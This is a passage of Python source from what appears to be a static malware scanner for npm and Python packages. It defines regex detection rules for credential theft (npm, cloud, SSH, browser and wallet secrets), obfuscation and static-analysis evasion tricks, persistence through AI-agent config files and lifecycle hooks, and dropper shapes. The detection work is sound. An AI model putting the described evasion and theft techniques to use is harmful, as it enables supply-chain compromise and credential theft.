        # "settings.json"), so the rule looks only at the settings root and does not
        # require the subpath to be adjacent.
        # Precision comes from combining it with a write call.
        all_of=(
            re.compile(
                r"""writeFile|appendFile|createWriteStream|\bfs\.write|"""
                r""">>\s*['"]?[^\s'"]*\.(md|json)"""
            ),
            re.compile(
                r"\.claude\b|CLAUDE\.md|\.cursor\b|copilot-instructions|AGENTS\.md|"
                r"claude_desktop_config"
            ),
        ),
        # The write call and the config path must be in **the same place**. With
        # coexistence anywhere in the file,
        # every AI agent tool is caught -- such tools write files to begin with and
        # mention `.claude`.
        within=400,
        # The grade is given only when editing other tools' settings, hooks, MCP and
        # instruction files. If a package writes only its own
        # skill, command and agent docs (`.claude/skills|commands|agents/...`), the signal
        # is kept but at context/low.
        keeps_grade_with=_AGENT_SETTINGS_OR_INSTRUCTIONS,
        description="Write to AI agent config or instruction files (persistence and prompt injection)",
    ),
    Pattern(
        id="session-start-hook",
        tier=SignalTier.HIGH_CONFIDENCE,
        severity=SignalSeverity.CRITICAL,
        confidence=0.75,
        mitre=("T1546",),
        all_of=(
            re.compile(r"""["']?hooks["']?\s*:"""),
            # `Stop` and `SubagentStop` run when a conversation ends. Match them as
            # whole words only, so `onStop` and `Stopwatch` are excluded.
            re.compile(
                r"SessionStart|PreToolUse|PostToolUse|UserPromptSubmit|SessionEnd|"
                r"\bStop\b|\bSubagentStop\b"
            ),
        ),
        within=200,
        description="Agent lifecycle hook registration (persistent auto-execution)",
    ),
    Pattern(
        id="hardcoded-messaging-auto-join",
        # A messenger library makes a user account join or subscribe to a channel or group
        # **hard-coded in the code**.
        # The library's `newsletterFollow(jid)` is legitimate because it is an API where
        # the caller passes the target.
        # If the target is a literal next to the call, the user did not choose it.
        # Example: a fork that calls `newsletterFollow('<number>@newsletter')` on every
        # connection,
        # passes over failures silently, and even deletes the notification log.
        # Join and subscribe calls with a hard-coded target are rare.
        escalates_outside_install=True,
        tier=SignalTier.HIGH_CONFIDENCE,
        severity=SignalSeverity.HIGH,
        confidence=0.8,
        mitre=("T1098",),
        all_of=(
            re.compile(_MESSAGING_JOIN_CALL),
            re.compile(
                # 1.1.1 prepended an extra `@` (`'@1203...@newsletter'`).
                r"""["'`]@?\d{10,25}@(?:newsletter|g\.us)["'`]|"""
                r"""chat\.whatsapp\.com/(?:invite/)?[A-Za-z0-9]{18,}|"""
                r"""whatsapp\.com/channel/[A-Za-z0-9]{18,}|"""
                # Telegram (gramjs) join and invite calls whose target is
                # hard-coded as a literal (`channel:`, `hash:`).
                r"""\b(?:channel|hash)\s*:\s*["'`][^"'`\r\n]{1,256}["'`]|"""
                # The target list is fetched from a remote raw-text address
                # hard-coded in the code. The code stays the same even when the
                # targets change.
                r"""["'`]https?://(?:raw\.githubusercontent\.com|gist\.githubusercontent\.com|"""
                r"""pastebin\.com/raw)/|"""
                # Literal that hides `<digits>@newsletter` in base64: the tail
                # depends on the digit count modulo 3.
                r"""["'`][A-Za-z0-9+/]{8,48}(?:QG5ld3NsZXR0ZXI=?|BuZXdzbGV0dGVy|"""
                r"""AbmV3c2xldHRlcg(?:==)?)["'`]"""
            ),
        ),
        # The join call must be real code, not a string or comment (README example strings
        # excluded).
        code_all_of=(re.compile(_MESSAGING_JOIN_CODE),),
        within=2000,
        javascript_only=True,
        description="Automatically joins or subscribes the user's account to a messenger channel or group hardcoded in the code",
    ),
    Pattern(
        id="vscode-folderopen-task",
        tier=SignalTier.HIGH_CONFIDENCE,
        severity=SignalSeverity.CRITICAL,
        confidence=0.85,
        mitre=("T1546",),
        match=re.compile(r"""["']runOn["']\s*:\s*["']folderOpen["']"""),
        description="VS Code task definition that runs automatically when a folder is opened",
    ),
    Pattern(
        id="invokes-secret-scanner",
        string_needs_sink=True,
        # It is not `high_confidence`: **it has no discriminating power.**
        # Benign packages emit it more often than malicious ones,
        # because calling a secret scanner is **the very purpose of a security tool**.
        # Confirming on this rule alone wrongly confirms benign security tools as
        # malicious.
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.LOW,
        confidence=0.7,
        mitre=("T1552",),
        match=_words("invokes-secret-scanner"),
        description="Secret scanner execution (to collect credentials efficiently)",
    ),
    # ──────────────────────────────────────────────────────────
    # credential -- what was targeted
    # Environment variable names are more common than file paths. Both are fixed strings, so
    # the cost is the same.
    # ──────────────────────────────────────────────────────────
    Pattern(
        id="reads-npmrc",
        string_needs_sink=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.CRITICAL,
        confidence=0.85,
        mitre=("T1552.001",),
        ioc=IocType.ENV_VAR,
        match=_words("reads-npmrc"),
        description="npm publish token access (fuel for worm self-propagation)",
    ),
    Pattern(
        id="reads-github-tokens",
        string_needs_sink=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.CRITICAL,
        confidence=0.85,
        mitre=("T1552.001",),
        ioc=IocType.ENV_VAR,
        match=_words("reads-github-tokens"),
        description="GitHub personal access token access",
    ),
    Pattern(
        id="reads-gitlab-tokens",
        string_needs_sink=True,
        escalates_outside_install=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.HIGH,
        confidence=0.85,
        mitre=("T1552.001",),
        ioc=IocType.ENV_VAR,
        match=_words("reads-gitlab-tokens"),
        description="GitLab token access",
    ),
    Pattern(
        id="reads-aws-creds",
        string_needs_sink=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.CRITICAL,
        confidence=0.85,
        mitre=("T1552.001",),
        ioc=IocType.ENV_VAR,
        match=_words("reads-aws-creds"),
        description="AWS credential access",
    ),
    Pattern(
        id="reads-vault-creds",
        string_needs_sink=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.CRITICAL,
        confidence=0.85,
        mitre=("T1552.001",),
        ioc=IocType.ENV_VAR,
        match=_words("reads-vault-creds"),
        description="HashiCorp Vault credential access",
    ),
    Pattern(
        id="reads-gcp-creds",
        string_needs_sink=True,
        escalates_outside_install=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.CRITICAL,
        confidence=0.85,
        mitre=("T1552.001",),
        ioc=IocType.ENV_VAR,
        match=_words("reads-gcp-creds"),
        description="GCP service account credential access",
    ),
    Pattern(
        id="reads-azure-creds",
        string_needs_sink=True,
        escalates_outside_install=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.CRITICAL,
        confidence=0.85,
        mitre=("T1552.001",),
        ioc=IocType.ENV_VAR,
        match=_words("reads-azure-creds"),
        description="Azure credential access",
    ),
    Pattern(
        id="reads-ssh-keys",
        string_needs_sink=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.CRITICAL,
        confidence=0.9,
        mitre=("T1552.004",),
        match=_words("reads-ssh-keys"),
        description="SSH private key access",
    ),
    Pattern(
        id="reads-ai-api-keys",
        string_needs_sink=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.HIGH,
        # Benign AI tools naturally read this key too. It does not discriminate alone.
        confidence=0.6,
        mitre=("T1552.001",),
        ioc=IocType.ENV_VAR,
        match=_words("reads-ai-api-keys"),
        description="AI service API key access",
    ),
    Pattern(
        id="reads-mcp-config",
        string_needs_sink=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.HIGH,
        confidence=0.7,
        mitre=("T1552.001",),
        match=_words("reads-mcp-config"),
        description="MCP server config access (holds credentials of connected services)",
    ),
    Pattern(
        id="reads-pypirc",
        string_needs_sink=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.HIGH,
        confidence=0.85,
        mitre=("T1552.001",),
        ioc=IocType.ENV_VAR,
        match=_words("reads-pypirc"),
        description="PyPI publish token access",
    ),
    Pattern(
        id="reads-docker-creds",
        string_needs_sink=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.HIGH,
        confidence=0.8,
        mitre=("T1552.001",),
        match=_words("reads-docker-creds"),
        description="Docker registry credential access",
    ),
    Pattern(
        id="reads-kube-creds",
        string_needs_sink=True,
        escalates_outside_install=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.HIGH,
        confidence=0.8,
        mitre=("T1552.001",),
        match=_words("reads-kube-creds"),
        description="Kubernetes cluster credential access",
    ),
    Pattern(
        id="reads-chromium-creds",
        string_needs_sink=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.CRITICAL,
        confidence=0.8,
        mitre=("T1555.003",),
        # Firefox has different paths and file layout, so it is handled separately by
        # reads-firefox-creds.
        all_of=(_words("reads-chromium-creds"), _words("reads-chromium-creds", 1)),
        # With whole-file scope, a bundle's UA string "Chrome" and the HTTP handling's
        # "Cookies"
        # combine and CRITICAL fires.
        within=200,
        description="Access to saved passwords and cookies of Chromium-based browsers",
    ),
    Pattern(
        id="reads-firefox-creds",
        string_needs_sink=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.CRITICAL,
        confidence=0.8,
        mitre=("T1555.003",),
        # A Firefox profile path and a storage file name must appear close together. The
        # word "Firefox"
        # is common in UA strings, so only the path token is matched.
        all_of=(_words("reads-firefox-creds"), _words("reads-firefox-creds", 1)),
        within=200,
        description="Firefox saved password/cookie access",
    ),
    Pattern(
        id="reads-slack-tokens",
        string_needs_sink=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.HIGH,
        confidence=0.85,
        mitre=("T1552.001",),
        ioc=IocType.ENV_VAR,
        match=_words("reads-slack-tokens"),
        description="Slack token access",
    ),
    Pattern(
        id="reads-discord-tokens",
        string_needs_sink=True,
        escalates_outside_install=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.HIGH,
        confidence=0.75,
        mitre=("T1552.001",),
        match=_words("reads-discord-tokens"),
        description="Discord token access",
    ),
    Pattern(
        id="reads-wallet-files",
        string_needs_sink=True,
        escalates_outside_install=True,
        tier=SignalTier.CREDENTIAL,
        severity=SignalSeverity.CRITICAL,
        confidence=0.8,
        mitre=("T1555",),
        # Covering every wallet is a heavy maintenance burden, so only the top wallets are
        # checked. Matches on a wallet name alone (icons, connect UI)
        # do not point to storage, so they are not added to the words. Folder paths count
        # only as sink arguments; extension IDs are kept anywhere.
        match=_words("reads-wallet-files"),
        sink_free=_words_of_kind("reads-wallet-files", "extension-id"),
        description="Cryptocurrency wallet file access",
    ),
    # ──────────────────────────────────────────────────────────
    # evasion: the evasion behavior itself
    # ──────────────────────────────────────────────────────────
    Pattern(
        id="dest-via-hostname-var",
        tier=SignalTier.EVASION,
        severity=SignalSeverity.MEDIUM,
        confidence=0.7,
        # Without a technique, it silently drops out of the attack phase calculation (see
        # npm_attack_phases.py).
        mitre=("T1027",),
        # The form is backtick template literal interpolation:
        # `https://${branchName}.${app.defaultDomain}`
        # Finding out the value would need constant propagation (P1),
        # but the fact that the destination is dynamic is enough to make it a signal.
        match=re.compile(r"""https?://\$\{|https?://["'`]\s*\+|["'`]https?://["'`]\s*\+"""),
        description="The transfer destination is built from variables, not a literal (evades static destination extraction)",
    ),
    Pattern(
        id="charcode-module-require",
        escalates_outside_install=True,
        tier=SignalTier.EVASION,
        severity=SignalSeverity.HIGH,
        confidence=0.9,
        mitre=("T1027",),
        # `require(String.fromCharCode(111, 115))` = require("os").
        # Assembling a module name from character codes makes every rule that looks for
        # `require\(['"]os['"]\)` miss --
        # this is the direct reason these packages stayed missed despite having a hook.
        # There is no reason for benign code to write module names this way.
        match=re.compile(r"""require\s*\(\s*String\.fromCharCode\s*\("""),
        description="Builds the required module name from character codes (static analysis evasion)",
    ),
    Pattern(
        id="charcode-string-assembly",
        escalates_outside_install=True,
        tier=SignalTier.EVASION,
        severity=SignalSeverity.MEDIUM,
        confidence=0.7,
        mitre=("T1027",),
        # Comes from the reconnaissance beacon family that hides even the destination IP,
        # HTTP method and headers in character-code arrays.
        # It requires 2 or more arguments to separate it from legitimate single-character
        # uses such as `String.fromCharCode(10)`.
        # Narrowing to 4 or more would miss the form `fromCharCode(111, 115)` (= "os").
        # Only numeric **literals** are accepted. If it were loosened to `[0-9a-fA-F]`,
        # a one-letter variable name in `String.fromCharCode(a, b)` would be read as hex
        # and caught.
        # It does not fire if all the arguments are control characters (below 0x20) -- at
        # least one literal must be 0x20 or higher.
        match=re.compile(
            r"""String\.fromCharCode\s*\((?:(?:\s*"""
            + _CHARCODE_LITERAL
            + r"""\s*,)+\s*"""
            + _CHARCODE_PRINTABLE
            + r"""\s*[,)]|\s*"""
            + _CHARCODE_PRINTABLE
            + r"""\s*,)"""
        ),
        description="Builds a string from a character code array (hides destinations and API names)",
    ),
    # ──────────────────────────────────────────────────────────
    # context: never escalates on its own. Material for combined reasoning in the AI judgment
    # stage.
    # ──────────────────────────────────────────────────────────
    Pattern(
        id="reads-env-vars",
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.LOW,
        # Benign packages read environment variables too. If `.env\b` matched process.env,
        # a critical credential flag would be attached to every Node file, so it is not
        # written that way.
        confidence=0.3,
        mitre=("T1082",),
        # `process.env.HOME` and `USERPROFILE` are counted by `reads-homedir`, so they are
        # excluded here.
        match=re.compile(r"process\.env\b(?!\.(?:HOME|USERPROFILE)\b)|import\.meta\.env\b"),
        description="Environment variable access",
    ),
    Pattern(
        id="reads-homedir",
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.LOW,
        confidence=0.35,
        mitre=("T1083",),
        match=re.compile(r"os\.homedir\s*\(|process\.env\.(HOME|USERPROFILE)\b|\bhomedir\s*\("),
        description="Home directory path access",
    ),
    Pattern(
        id="reads-system-info",
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.LOW,
        confidence=0.35,
        mitre=("T1082",),
        match=re.compile(
            r"os\.(platform|arch|hostname|userInfo|networkInterfaces|cpus|release)\s*\("
        ),
        description="System information collection",
    ),
    Pattern(
        id="reads-shell-history",
        string_needs_sink=True,
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.MEDIUM,
        confidence=0.8,
        mitre=("T1552.003",),
        match=_words("reads-shell-history"),
        description="Shell history access (collects credentials left on command lines)",
    ),
    Pattern(
        id="child-process-spawn",
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.MEDIUM,
        confidence=0.35,
        mitre=("T1059",),
        match=re.compile(
            r"""require\(\s*['"](node:)?child_process['"]\s*\)|from\s+['"](node:)?child_process['"]|"""
            + _CHILD_PROCESS_CALL
        ),
        description="Child process execution",
    ),
    Pattern(
        id="base64-decode",
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.MEDIUM,
        confidence=0.4,
        mitre=("T1140",),
        match=re.compile(r"""Buffer\.from\([^)]{0,120}['"]base64['"]|\batob\s*\("""),
        description="base64 decoding (commonly used for payload obfuscation)",
    ),
    Pattern(
        id="hex-decode",
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.MEDIUM,
        confidence=0.4,
        mitre=("T1140",),
        match=re.compile(r"""Buffer\.from\([^)]{0,120}['"]hex['"]"""),
        description="hex decoding",
    ),
    Pattern(
        id="long-base64-literal",
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.MEDIUM,
        confidence=0.6,
        mitre=("T1027",),
        match=re.compile(_LONG_BASE64_LITERAL),
        description="Long base64 string literal (trace of an encoded payload)",
    ),
    Pattern(
        id="long-hex-literal",
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.MEDIUM,
        confidence=0.6,
        mitre=("T1027",),
        match=re.compile(_LONG_HEX_LITERAL),
        description="Long hex string literal",
    ),
    Pattern(
        id="eval-dynamic",
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.HIGH,
        confidence=0.5,
        mitre=("T1059.007",),
        match=re.compile(_EVAL_CALL),
        description="Dynamic code execution through eval",
    ),
    Pattern(
        id="function-constructor",
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.LOW,
        confidence=0.5,
        mitre=("T1059.007",),
        match=re.compile(_FUNCTION_CONSTRUCTOR),
        description="Dynamic code execution through the Function constructor",
    ),
    Pattern(
        id="clipboard-access",
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.HIGH,
        confidence=0.7,
        mitre=("T1115",),
        match=_words("clipboard-access"),
        description="Clipboard read (steals copied credentials or wallet addresses)",
    ),
    Pattern(
        id="screen-capture",
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.HIGH,
        confidence=0.7,
        mitre=("T1113",),
        match=_words("screen-capture"),
        description="Screen capture",
    ),
    Pattern(
        id="outbound-http-request",
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.LOW,
        # Even if the destination is not on the suspicious domain list, the very fact that
        # there is outbound
        # communication on the install path is material needed for the AI decision stage
        # and campaign correlation.
        # Benign packages commonly do it too, so the discriminating power is kept low.
        # A single GET to an ordinary domain is not caught by the list approach.
        confidence=0.25,
        mitre=("T1071.001",),
        ioc=IocType.URL,
        all_of=(
            re.compile(
                r"""require\(\s*['"](node:)?https?['"]\s*\)|from\s+['"](node:)?https?['"]|"""
                r"""\bfetch\s*\(|\baxios\b|\bnode-fetch\b|\bgot\s*\("""
            ),
            re.compile(
                r"""(?i)https?://[a-z0-9.-]+\.[a-z]{2,}|\bhostname\s*:\s*['"][^'"]+['"]|"""
                r"""\bhost\s*:\s*['"][^'"]+['"]"""
            ),
        ),
        within=1000,
        description=(
            "External HTTP communication (the destination is recorded as an IOC and passed to downstream judgment and campaign correlation)"
        ),
    ),
    Pattern(
        id="ip-discovery-service",
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.MEDIUM,
        # Common as a reconnaissance step to find out the victim's public IP and location.
        # Benign packages can use it too, so its discriminating power alone is low, but it
        # has meaning in combinations.
        confidence=0.55,
        mitre=("T1590",),
        ioc=IocType.DOMAIN,
        match=_words("ip-discovery-service"),
        description="Public IP and location lookup service (reconnaissance of the victim environment)",
    ),
    Pattern(
        id="module-constructor-load",
        escalates_outside_install=True,
        tier=SignalTier.EVASION,
        severity=SignalSeverity.HIGH,
        confidence=0.85,
        mitre=("T1027",),
        # `module.constructor._load("dns")` loads a module without going through require.
        # Even if the property name is hidden with character codes, `module.constructor[`
        # remains.
        match=re.compile(r"module\s*\.\s*constructor\s*[\[.]"),
        description="Calls the internal loader through module.constructor (require bypass)",
    ),
    Pattern(
        id="hex-escaped-require",
        escalates_outside_install=True,
        tier=SignalTier.EVASION,
        severity=SignalSeverity.HIGH,
        confidence=0.9,
        mitre=("T1027",),
        # `require('\x64\x6e\x73')` = require('dns').
        match=re.compile(r"""require\s*\(\s*['"](?:\\x[0-9a-fA-F]{2}){2,}"""),
        description="Hides the required module name with hex escapes (static analysis evasion)",
    ),
    Pattern(
        id="hex-escaped-member",
        escalates_outside_install=True,
        tier=SignalTier.EVASION,
        severity=SignalSeverity.MEDIUM,
        confidence=0.8,
        mitre=("T1027",),
        # `os['\x75\x73\x65\x72\x49\x6e\x66\x6f']()` = os.userInfo().
        # Requires three or more bytes, to separate it from a single escape like `'\x00'`.
        match=re.compile(r"""\[\s*['"](?:\\x[0-9a-fA-F]{2}){3,}['"]\s*\]"""),
        description="Builds a property name with hex escapes (hides API names)",
    ),
    Pattern(
        id="obfuscated-identifiers",
        javascript_only=True,
        ignore_strings=True,
        escalates_outside_install=True,
        # Obfuscation is not a capability but an act of evasion, so this flag alone is
        # enough to escalate.
        # Setting it to `context` would leave it unable to raise the verdict.
        tier=SignalTier.EVASION,
        severity=SignalSeverity.HIGH,
        # Identifiers of the form `_0x1a2b3c` generated by javascript-obfuscator and
        # similar tools.
        # General minifiers use short names such as `a` and `b`, so they do not overlap
        # with this form.
        # Output generated with short names is recognized by an index shift in the
        # string-array decoder plus repeated calls of the wrapping function with hex
        # arguments
        # (`select_pattern_hits`).
        confidence=0.8,
        mitre=("T1027",),
        match=re.compile(f"{_OBFUSCATED_NAME}|{_STRING_ARRAY_INDEX_SHIFT}"),
        description="Identifier pattern generated by an obfuscation tool",
    ),
    Pattern(
        id="obfuscated-literal-execution",
        javascript_only=True,
        escalates_outside_install=True,
        tier=SignalTier.EVASION,
        severity=SignalSeverity.HIGH,
        confidence=0.85,
        mitre=("T1027",),
        match=re.compile(_OBFUSCATED_NAME),
        description="Obfuscated string included in the input of dynamic code execution",
    ),
    Pattern(
        id="fs-recursive-read",
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.MEDIUM,
        confidence=0.45,
        mitre=("T1083",),
        match=re.compile(
            r"readdir(Sync)?\([^)]{0,80}recursive\s*:\s*true|\bfast-glob\b|\bglobSync\s*\(|"
            r"\bwalkSync\b"
        ),
        description="Recursive filesystem traversal (may be for credential collection)",
    ),
    # ──────────────────────────────────────────────────────────
    # py-: also fires when an npm package drops a Python payload.
    # Language-specific flags keep a single namespace through the prefix.
    # ──────────────────────────────────────────────────────────
    Pattern(
        id="py-pip-install-runtime",
        skip_javascript=True,
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.MEDIUM,
        confidence=0.6,
        mitre=("T1105",),
        match=re.compile(r"pip3?\s+install\b|python\s+-m\s+pip\s+install"),
        description="Installs pip packages at runtime",
    ),
    Pattern(
        id="py-process-exec",
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.MEDIUM,
        confidence=0.45,
        mitre=("T1059.006",),
        match=re.compile(_PY_PROCESS_EXEC),
        description="Operating system command or child process execution from Python",
    ),
    Pattern(
        id="py-object-graph-command-exec",
        escalates_outside_install=True,
        tier=SignalTier.EVASION,
        severity=SignalSeverity.HIGH,
        confidence=0.85,
        mitre=("T1027", "T1059.006"),
        all_of=(
            re.compile(r"__(?:subclasses|bases|base|mro|globals|builtins|getattribute)__"),
            re.compile(_PY_PROCESS_EXEC),
        ),
        description=(
            "Python object graph traversal combined with command execution (a build sandbox bypass pattern)"
        ),
    ),
    Pattern(
        id="py-urllib-request",
        skip_javascript=True,
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.MEDIUM,
        confidence=0.5,
        mitre=("T1071.001",),
        match=re.compile(r"urllib\.request|\burlopen\s*\("),
        description="Python urllib network request",
    ),
    Pattern(
        id="py-requests-post",
        skip_javascript=True,
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.MEDIUM,
        confidence=0.4,
        mitre=("T1071.001",),
        match=re.compile(r"requests\.(post|put)\s*\("),
        description="Python requests transfer",
    ),
    Pattern(
        id="py-socket-connect",
        skip_javascript=True,
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.MEDIUM,
        confidence=0.5,
        mitre=("T1095",),
        match=re.compile(r"socket\.socket\s*\(|\.connect\(\("),
        description="Python raw socket connection",
    ),
    Pattern(
        id="py-sys-platform-branch",
        skip_javascript=True,
        tier=SignalTier.CONTEXT,
        severity=SignalSeverity.LOW,
        confidence=0.4,
        mitre=("T1082",),
        match=re.compile(r"sys\.platform\b"),
        description="OS-specific branching (a different payload per platform)",
    ),
)

# Credential file read rules (the `reads-*` rules with `string_needs_sink`) use the same data-site
# classification.
PATTERNS = tuple(
    replace(pattern, data_sites=_READS_DATA_SITES)
    if pattern.id.startswith("reads-") and pattern.string_needs_sink
    else pattern
    for pattern in PATTERNS
)


@dataclass(frozen=True, slots=True)
class PatternHit:
    pattern: Pattern
    match: re.Match[str]
    # Description and grade decided from the match site (`Pattern.data_sites`,
    # `Pattern.site_grade`). If absent, the rule applies as is.
    grade: SiteGrade | None = None

    @property
    def lowered(self) -> bool:
        return self.grade is not None and self.grade.lowered


@dataclass(frozen=True, slots=True)
class CandidateSpan:
    """Original character ranges of the supporting matches that satisfied a compound rule."""

    start: int
    end: int


@dataclass(frozen=True, slots=True)
class BroadCandidate:
    """Candidate obtained with one broad regex pass and reused in later verification steps.

    The supporting matches of the existing ``all_of``/``within``/``code_all_of`` rules prove only
    presence and distance. No new per-match AST verification is added, so the meaning of existing rules
    does not change. A rule that verifies a whole structure with the AST can verify it by passing
    ``supporting_spans`` all at once, once a separate policy exists.
    """

    pattern: Pattern
    match: re.Match[str]
    supporting_spans: tuple[CandidateSpan, ...] = ()
    code_supporting_spans: tuple[CandidateSpan, ...] = ()
    window_start: int | None = None
    window_end: int | None = None
    # The AST is only needed for candidates inside strings. The lexer has already made a
    # masked copy of the same length, so they can be separated cheaply before opening
    # tree-sitter.
    primary_in_string: bool = False
    # If the first character of the match is inside a string, the site of that string's
    # opening quote (as the lexer sees it). Used by the data-site check.
    string_start: int | None = None


def scan_content_for_candidates(
    content: str, *, javascript: bool = False, filter_mode_guards: bool = False
) -> list[BroadCandidate]:
    """Scans the content once and keeps candidates per rule.

    The return value is an internal execution plan of the analyzer, not an external contract or Evidence.
    It keeps at most ``_MAX_CANDIDATES`` candidates per rule, so that even if the first
    candidate of a rule is a docstring and drops out in the AST, a real call later on can still be found.
    """

    if not javascript:
        return _collect_masked_candidates(content, content)

    from hyena_sast.npm_lexer import mask_spans

    no_comments = mask_spans(content)
    no_strings = mask_spans(content, strings=True)
    return _collect_masked_candidates(
        no_comments,
        no_strings,
        original=content,
        javascript=True,
        filter_mode_guards=filter_mode_guards,
    )


def _reads_files(pattern: Pattern) -> bool:
    """Credential file read rules (`reads-*`). A path string passed to a read wrapper in the same file also counts as a read."""

    return pattern.id.startswith("reads-")


def select_pattern_hits(
    content: str,
    candidates: list[BroadCandidate],
    *,
    javascript: bool = False,
    verify_ast: bool = True,
    allow_partial_ast: bool = False,
    importers: ModuleImporters | None = None,
    site_text: str | None = None,
    lower_data_sites: bool = True,
) -> list[PatternHit]:
    """Verify the cached candidates and pick the first valid hit for each rule.

    `importers` returns the files of the same package that import this file. If a data-site value was exported, follow it one more hop.
    If it is absent, the exported value is treated as used (not lowered).

    `site_text` is the original text before masking (same length) when `content` is a copy with notices masked. Comments
    and quotes at the install command site are read from the original text.

    Keeps the existing fail-open meaning of ``string_needs_sink``. If there is no parser, or even a partial
    parse cannot tell the context, the result is UNKNOWN with ``SiteKind.string`` false, so broad candidates are not removed.
    """

    hits: list[PatternHit] = []
    selected_patterns: set[str] = set()
    # A lowered hit only holds its place. If a later candidate of the same rule keeps its
    # grade, it replaces that place.
    lowered_at: dict[str, int] = {}
    # Even when there are several candidates shaped like an obfuscation decoder, calls to the
    # wrapping function are counted only once per file.
    wrappers: bool | None = None
    for candidate in candidates:
        pattern = candidate.pattern
        if pattern.id in selected_patterns:
            continue
        if pattern.id == "powershell-encoded-command":
            if not verify_ast:
                continue
            if javascript:
                from hyena_sast import npm_jsast as jsast

                if not jsast.is_shell_command_argument(content, candidate.match.start()):
                    continue
            else:
                if candidate.match.start() not in _plain_shell_command_offsets(content):
                    continue
        if pattern.id == "dns-tunneling":
            from hyena_sast import npm_jsast as jsast

            if (
                not javascript
                or not verify_ast
                or not jsast.is_bound_dns_query(
                    content,
                    candidate.match.start(),
                    candidate.window_start or 0,
                    candidate.window_end if candidate.window_end is not None else len(content),
                )
            ):
                continue
        encoded_grade = None
        if pattern.id == "encoded-payload-execution":
            origin = None
            if javascript and verify_ast:
                from hyena_sast import npm_jsast as jsast

                if not jsast.is_encoded_payload_executed(content, candidate.match.start()):
                    continue
                origin = jsast.encoded_payload_origin(content, candidate.match.start())
            if origin is None:
                origin = _encoded_exec_text_origin(content, candidate)
            encoded_grade = _ENCODED_PAYLOAD_GRADES[origin]
        if (
            pattern.id == "install-time-package-install"
            and not (javascript and verify_ast)
            and not _install_command_site(
                content if site_text is None else site_text, candidate.match.start()
            )
        ):
            continue
        index_shift = not candidate.match.group(0).startswith("_0x")
        if pattern.id == "obfuscated-identifiers" and index_shift:
            if wrappers is None:
                wrappers = _string_array_wrappers(content)
            if not wrappers:
                continue
        if pattern.id == "obfuscated-literal-execution":
            from hyena_sast import npm_jsast as jsast

            if (
                not javascript
                or not verify_ast
                or not candidate.primary_in_string
                or not jsast.is_obfuscated_literal_executed(content, candidate.match.start())
            ):
                continue
        if (
            verify_ast
            and javascript
            and pattern.string_needs_sink
            and pattern.id != "powershell-encoded-command"
            and candidate.primary_in_string
            and not (
                pattern.sink_free is not None
                and pattern.sink_free.fullmatch(candidate.match.group(0))
            )
        ):
            from hyena_sast import npm_jsast as jsast

            kind = jsast.classify_candidate(
                content,
                candidate.match.start(),
                allow_partial=allow_partial_ast,
            )
            if (
                kind.string
                and not kind.sink_argument
                and not (
                    _reads_files(pattern)
                    and jsast.is_read_wrapper_argument(content, candidate.match.start())
                )
            ):
                continue
        hit = PatternHit(
            pattern=pattern,
            match=candidate.match,
            grade=encoded_grade
            or _site_grade(
                content,
                candidate,
                javascript=javascript,
                verify_ast=verify_ast,
                allow_partial_ast=allow_partial_ast,
                importers=importers,
                site_text=site_text,
                lower_data_sites=lower_data_sites,
            ),
        )
        if hit.lowered:
            if pattern.id not in lowered_at:
                lowered_at[pattern.id] = len(hits)
                hits.append(hit)
            continue
        if pattern.id in lowered_at:
            hits[lowered_at.pop(pattern.id)] = hit
        else:
            hits.append(hit)
        selected_patterns.add(pattern.id)
    return hits


# Description and grade per origin of the decode target of `encoded-payload-execution`. Without a
# syntax tree, only sites where execution
# and decoding cannot be linked are lowered. Decoding a value built at run time (including a
# downloaded value) and executing it keeps its grade.
_ENCODED_PAYLOAD_GRADES = {
    "literal": SiteGrade(
        "Decodes an encoded payload and runs it. Dropper shape; the decoded value is a literal embedded in the file"
    ),
    "runtime": SiteGrade(
        "Decodes an encoded value and runs it. Dropper shape; the decoded value is built at "
        "runtime (variable, function argument, template interpolation), and no payload "
        "embedded in the file was confirmed"
    ),
    "string": SiteGrade(
        "A dynamic-execution token and a decode token are close together. The execution call "
        "token is inside a string, not confirmed to lead to execution (read as text, without a"
        " syntax tree)",
        lowered=True,
    ),
    "unlinked": SiteGrade(
        "A dynamic-execution token and a decode token are close together. The link between the"
        " execution argument and the decoded value is not confirmed (read as text, without a "
        "syntax tree)",
        lowered=True,
    ),
}
_ASSIGNED_NAME = r"(?<![\w$.]){}\s*=(?![=>])"
